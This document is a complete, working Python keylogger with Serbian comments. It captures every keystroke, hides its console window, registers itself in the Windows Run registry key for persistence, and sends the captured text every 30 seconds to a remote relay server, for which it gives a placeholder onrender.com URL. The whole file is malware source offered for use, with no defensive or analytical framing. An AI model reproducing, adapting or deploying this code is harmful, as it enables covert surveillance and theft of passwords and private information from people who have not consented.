import os
import sys
import threading
import time
import requests
from pynput import keyboard

# ----- KONFIGURACIJA -----
# 🔁 OBAVEZNO: Zameni sa URL-om tvog servera na Renderu!
SERVER_URL = "https://tvoj-server.onrender.com/log"  # Npr. https://keylogger-relay.onrender.com/log
SEND_INTERVAL = 30  # Šalje svakih 30 sekundi

log_buffer = ""
buffer_lock = threading.Lock()

def on_press(key):
    global log_buffer
    try:
        log_buffer += key.char
    except AttributeError:
        special = {
            keyboard.Key.space: " ",
            keyboard.Key.enter: "\n",
            keyboard.Key.tab: "\t",
            keyboard.Key.backspace: "[BACKSPACE]",
            keyboard.Key.delete: "[DELETE]",
            keyboard.Key.shift: "[SHIFT]",
            keyboard.Key.ctrl_l: "[CTRL]",
            keyboard.Key.alt_l: "[ALT]",
            keyboard.Key.cmd: "[WIN]",
            keyboard.Key.up: "[UP]",
            keyboard.Key.down: "[DOWN]",
            keyboard.Key.left: "[LEFT]",
            keyboard.Key.right: "[RIGHT]",
        }
        log_buffer += special.get(key, f"[{str(key)}]")

def send_to_server(data):
    """Šalje logove na tvoj server na Renderu"""
    try:
        response = requests.post(SERVER_URL, data=data, timeout=10)
        if response.status_code == 200:
            print(f"✓ Poslato {len(data)} karaktera")
        else:
            print(f"✗ Server greška: {response.status_code}")
    except Exception as e:
        print(f"✗ Neuspešno slanje: {e}")

def periodic_sender():
    global log_buffer
    while True:
        time.sleep(SEND_INTERVAL)
        if log_buffer:
            with buffer_lock:
                to_send = log_buffer
                log_buffer = ""
            threading.Thread(target=send_to_server, args=(to_send,), daemon=True).start()

def hide_console():
    if sys.platform == "win32" and getattr(sys, 'frozen', False):
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)

def add_to_startup():
    """Dodaje program u Windows autostart"""
    try:
        import winreg
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        handle = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
        exe_path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        winreg.SetValueEx(handle, "KeyloggerRelay", 0, winreg.REG_SZ, f'"{exe_path}"')
        winreg.CloseKey(handle)
        print("✓ Program dodat u autostart")
    except Exception as e:
        print(f"✗ Nije moguće dodati u autostart: {e}")

if __name__ == "__main__":
    hide_console()
    add_to_startup()
    
    listener = keyboard.Listener(on_press=on_press)
    listener.daemon = True
    listener.start()
    print("✓ Keylogger listener pokrenut")
    
    sender_thread = threading.Thread(target=periodic_sender, daemon=True)
    sender_thread.start()
    print(f"✓ Slanje na server svakih {SEND_INTERVAL} sekundi")
    
    print("Keylogger je aktivan.")
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("Gašenje keyloggera...")
